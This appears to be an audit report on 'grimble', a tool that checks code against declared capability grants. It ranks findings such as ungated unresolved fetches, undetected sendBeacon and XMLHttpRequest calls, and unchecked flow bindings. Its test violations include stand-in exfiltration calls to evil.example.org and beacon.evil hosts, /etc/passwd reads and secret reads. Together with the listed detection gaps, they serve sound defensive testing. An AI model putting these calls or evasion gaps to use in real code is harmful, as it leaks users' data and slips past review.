# grimble effectiveness audit 2026-12g

> **Status:** current | **Owner:** grimble | **Decisions:** none | **Audience:** user

## Question and method

Does a design written in grimble constrain and verify real code? The audit judged from the outside as a skeptical user. Two scratch projects were built and run against a debug `grimble` binary.

- `shop`: about 30 files in Python, TypeScript, Rust, Go and shell. Seven nodes, capability grants (net, fs, env), two flows, four claims. Each file carried a deliberate violation of varying subtlety (direct call, aliased import, dynamic import, string concatenation, obfuscation) plus bait that must not alert (violating calls inside docstrings, comments and strings).
- `mini`: a two-file project used to test gate behaviour (`fail_on_unresolved`, node trust levels).

Ground truth came from reading the code. Timing: `grimble check` over `shop` took about 3 s in a debug build, so the authoring loop is fast.

## What works

- CAP001 detection is broad and correct across languages: Python (os.system, aliased subprocess, http.client, socket, httpx, urllib3, popen aliases, shutil, pathlib, open, `__import__("os").system`, exec strings, ctypes), Rust (Command, UdpSocket, reqwest, OpenOptions, remove_dir_all, File::create, libc::system, `use std::fs as f`), TS (fetch, axios, WebSocket, EventSource, exec, writeFileSync), Go (http.Get, exec.Command, os.WriteFile) and shell (curl, rm, sh).
- Docstring and comment bait produced no false alarms.
- Scoped arguments work: an `urlopen` to an ungranted host and `/etc/passwd` against a `/etc/hostname` grant are errors that name granted and actual values.
- Transitive attribution charges a caller for its callee's effect. CAP002 flags unused grants. SYS013 catches undeclared cross-node imports. SYS004 and SYS009 catch flows with no code or a missing symbol.
- `frob:waive CAP001` comments do not silence CAP001.
- Diagnostics are actionable: they print the narrowest grant to add, name registry typos, and `grimble why file:line` explains a verdict.

## Ground truth versus report

| Violation | grimble result |
| --- | --- |
| TS `fetch("https://evil.example.org/e?x=" + ev)` under a `trusted` node | unresolved only, gate passes (F1) |
| TS `fetch("https://" + host)` | unresolved only, gate passes (F1) |
| `env.read` of a secret under `trusted` | unresolved (warn-level), gate passes (F1) |
| TS `navigator.sendBeacon("https://beacon.evil...")` | undetected, `why` says allowed (F2) |
| TS `new XMLHttpRequest()` | undetected (F2) |
| Flow `adapters_to_core` bound to two unrelated symbols | passes (F3) |
| Flow `store_to_core` bound opposite to the call direction | passes (F3) |
| `core` imports `adapters` with flow `adapters -> core` and `claim noflow core -> adapters` | passes (F4) |
| Go `os.ReadFile("tools/config.json")` with a literal grant | unresolved, argument not extracted (F5) |
| `may ... via` as documented | MDL000 parse error (F6) |

## Findings, ranked

### F1. Gate passes on decisively outside-the-grant code under `trusted` (high)

In `mini`, `fetch("https://evil.example.org/e?x=" + ev)` and `os.environ` reads of a secret are reported only as unresolved, with 0 required findings and exit 0 ("check: ok"). The literal prefix names a host outside the grant, so the result is decidable and should be refuted, not unresolved. The guide tutorial uses `trusted` throughout, so the default model weakens enforcement. With `foreign` or `authenticated`, `env.read` becomes an error but the unresolved `net.connect` still does not gate.

Repro: node `app : trusted` with `may net.connect("api.ok.example.com")`; file `src/a.ts` with the fetch above; `grimble check` exits 0.

### F2. TS `navigator.sendBeacon` and `XMLHttpRequest` are not detected (medium)

`navigator.sendBeacon("https://beacon.evil...")` with a literal host and `new XMLHttpRequest()` give no CAP001. `grimble why web/src/track.ts:3` and `:7` say "allowed". Plain false negatives on common browser exfil channels.

### F3. Flow bindings are checked for existence only (medium)

A flow `adapters_to_core` with producer `svc/adapters/http.py::charge` and consumer `svc/core/pricing.py::discount` (no call or data relation) passes. A flow `store_to_core` bound producer `db.save` and consumer `orders.place`, where `place` calls `save` (the opposite direction), also passes. Only SYS004 and SYS009 (symbol exists) apply. Flows give false confidence that the declared dataflow is real.

### F4. No code-checked layering rule; `noflow` claims are model-only (medium)

SYS013 permits an import in either direction of a declared flow (documented). `core` importing `adapters` is accepted when the flow is `adapters -> core`, and `claim noflow core -> adapters` passes while `svc/core/orders.py` imports `svc.adapters.http`, because claims only evaluate declared flows, not code. The only code-judged claim is `never NODE uses ATOM`. A design cannot say "A must not depend on B" and have it verified.

### F5. Go literal-path arguments are not extracted (medium)

`os.ReadFile("tools/config.json")` against a grant of exactly that path is reported "argument cannot be resolved statically". Scoped grants are therefore unenforceable for Go (Go is F1 fidelity in `docs/reference/languages.md`, but a literal first argument is the simplest case).

### F6. `may ... via` is specified but does not parse (medium)

`docs/design/grimble/capabilities.md` section 5.3 and the grammar line (`grant = "may" atomref [ at ] [ via ] ...`) document `may C via S`. The parser (`crates/grimble-model/src/parse.rs`, `may()`) accepts only `at`. Writing `may net.connect("...") because="x" via "svc/adapters/http.py::charge";` gives `MDL000 unexpected a string, expected =` with no hint. `provides ... via` parses. Without `may ... via`, transitive attribution forces a caller node to hold the capability of any adapter function it calls.

### F7. Silent swallowed evaluation error for `foreign` / `authenticated` nodes (low)

With a node declared `foreign` or `authenticated`, stderr carries `WARN gob_check::repo: evaluation failed; group result not cached group="repo:binding"` with no cause (reproduced with `-vv`). Not seen with `trusted`.

### F8. One missing `;` in a node body cascades (low)

An MDL000 in a node body drops the whole node, so every file it owns gets SYS001 and CAP001 errors. The real error is buried in noise.

### F9. Minor papercuts (low)

- `--only WAIVE001` says it is "neither a family nor a rule id; if it is a project rule in rules/*.grl", which misleads for a crunk rule id.
- CLAIM004 findings print no file:line.
- `subjects_examined` for CLAIM001 reads 1 with three `noflow` claims.
- A plain `check` on a project with no model is dominated by code-quality findings (COH001 on `main`, PATH001 on `/tmp/out`, LOG001/LOG002 on `os.system`).
- `sqlite3.connect("data/shop.db")` is not recognised as an fs use.

## Verdict

grimble does constrain capabilities well when the argument is a literal and the language is Python, Rust or TS. It gives false confidence in three places: unresolved arguments under `trusted` (F1), flow bindings that are never semantically checked (F3), and layering that cannot be expressed or verified (F4). Duplicate screening against earlier audits was done last; see the commit message for what was dropped.
